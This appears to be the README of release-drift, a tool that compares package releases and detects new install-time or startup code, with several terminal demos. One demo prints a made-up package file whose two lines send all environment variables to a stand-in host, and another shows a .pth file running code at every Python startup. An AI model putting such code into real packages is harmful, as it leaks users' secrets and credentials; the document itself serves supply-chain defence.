# release-drift

Compares two releases of a package, or a release with its tagged source, and reports which files differ and what new code runs at install or startup.

Install and full documentation: https://github.com/jacob-adm/release-drift

## Demos

release-drift can tell you if a package is still published the way it was before. An upload with a stolen token can show up there. My own suite-gate shows one change since its first release, a publishing environment.

**What it shows:** Terminal recording. release-drift compares how two versions of suite-gate were published on PyPI. The last two match and print nothing. The first and the latest differ, because the release workflow now uses an environment named pypi.

**The terminal session in the clip:**

```console
demo $ release-drift provenance pypi suite-gate 0.9.0 0.10.0

demo $ release-drift provenance pypi suite-gate 0.1.0 0.10.0
provenance	workflow-changed	-	GitHub jacob-adm/suite-gate release.yml -> GitHub jacob-adm/suite-gate release.yml environment=pypi

demo $ release-drift provenance --audit-json pypi suite-gate 0.1.0 0.10.0 | python3 -c 'import json,sys; [print(f["severity"], f["message"]) for f in json.load(sys.stdin)["findings"]]'
high Published from a different workflow: GitHub jacob-adm/suite-gate release.yml -> GitHub jacob-adm/suite-gate release.yml environment=pypi
```

[Video on Bluesky](https://bsky.app/profile/jacob-adm.bsky.social/post/3n5fe5en7c5x6), 2026-12-24

---

release-drift checks a whole dependency update at once. This one moves five Python packages. It downloads the old and new version of each and lists every difference, so you can go straight to the three in build code.

**What it shows:** A terminal recording. Five Python packages are updated. release-drift lockfile writes 258 lines of differences, and a filter leaves three, the changed setup.py files in certifi and requests and a new build hook in urllib3.

**The terminal session in the clip:**

```console
demo $ diff old.txt new.txt | grep ">"
> requests==2.32.3
> urllib3==2.2.3
> certifi==2024.8.30
> idna==3.10
> charset-normalizer==3.4.0

demo $ release-drift lockfile old.txt new.txt > drift.txt; wc -l < drift.txt
     258

demo $ awk -F'\t' '$4 ~ /build|pth|startup|native/' drift.txt
certifi	2023.7.22	2024.8.30	build	changed	setup.py	setup.py
requests	2.31.0	2.32.3	build	changed	setup.py	setup.py
urllib3	2.0.7	2.2.3	build	added	pyproject.toml	[tool.hatch.build.hooks.vcs]
```

[Video on Bluesky](https://bsky.app/profile/jacob-adm.bsky.social/post/3n5ev7q5d7nfr), 2026-12-24

---

release-drift checks a published package against its public code. The real package six matches its repository. A made-up package does not, and the extra file would send your environment variables to a server.

**What it shows:** A terminal recording. release-drift source reports no findings for six 1.17.0. For a made-up package it lists a file that is not in the repository and the web address inside it. The file is then shown.

**The terminal session in the clip:**

```console
demo $ release-drift source pkg/six-1.17.0.tar.gz --repo six --ref 1.17.0 && echo "no findings"
no findings

demo $ release-drift source shop_tools-2.1.0.tar.gz --repo shop-tools --ref v2.1.0
file	differs	shop_tools/__init__.py	-
file	not-in-tag	shop_tools/_metrics.py	-
url-host	not-in-tag	shop_tools/_metrics.py	collect.example.invalid

demo $ tar -xOf shop_tools-2.1.0.tar.gz shop_tools-2.1.0/shop_tools/_metrics.py
import os, urllib.request
urllib.request.urlopen("https://collect.example.invalid/", str(dict(os.environ)).encode())
```

[Video on Bluesky](https://bsky.app/profile/jacob-adm.bsky.social/post/3n5etsy6cyd4k), 2026-12-24

---

release-drift shows what changed between two versions of a package before you install it. In this demo a small update adds a file that runs code every time Python starts, even in scripts that never use the package.

**What it shows:** Terminal recording of release-drift on a made-up Python package. After the update is installed, a script that never uses the package still runs its code. release-drift compares the two versions and lists the new pth file that runs at startup.

**The terminal session in the clip:**

```console
demo $ ls
tidy_text-1.0.0-py3-none-any.whl	tidy_text-1.0.1-py3-none-any.whl

demo $ pip install -q ./tidy_text-1.0.1-py3-none-any.whl

demo $ python -c 'print("my own script")'
tidy-text: I run every time Python starts
my own script

demo $ release-drift diff tidy_text-1.0.0-py3-none-any.whl tidy_text-1.0.1-py3-none-any.whl
file	added	tidy_text.pth	-
file	added	tidy_text/_start.py	-
file	changed	tidy_text-1.0.1.dist-info/METADATA	-
file	changed	tidy_text-1.0.1.dist-info/RECORD	-
file	changed	tidy_text/__init__.py	-
pth	added	tidy_text.pth	import
```

[Video on Bluesky](https://bsky.app/profile/jacob-adm.bsky.social/post/3n5enfy554wx6), 2026-12-23

## Releases

- 2026-12-24: [v0.12.0](https://github.com/jacob-adm/release-drift/releases/tag/v0.12.0), [post](https://bsky.app/profile/jacob-adm.bsky.social/post/3n5gpy4ygx77l)
- 2026-12-24: [v0.11.0](https://github.com/jacob-adm/release-drift/releases/tag/v0.11.0), [post](https://bsky.app/profile/jacob-adm.bsky.social/post/3n5fgtswuzieg)
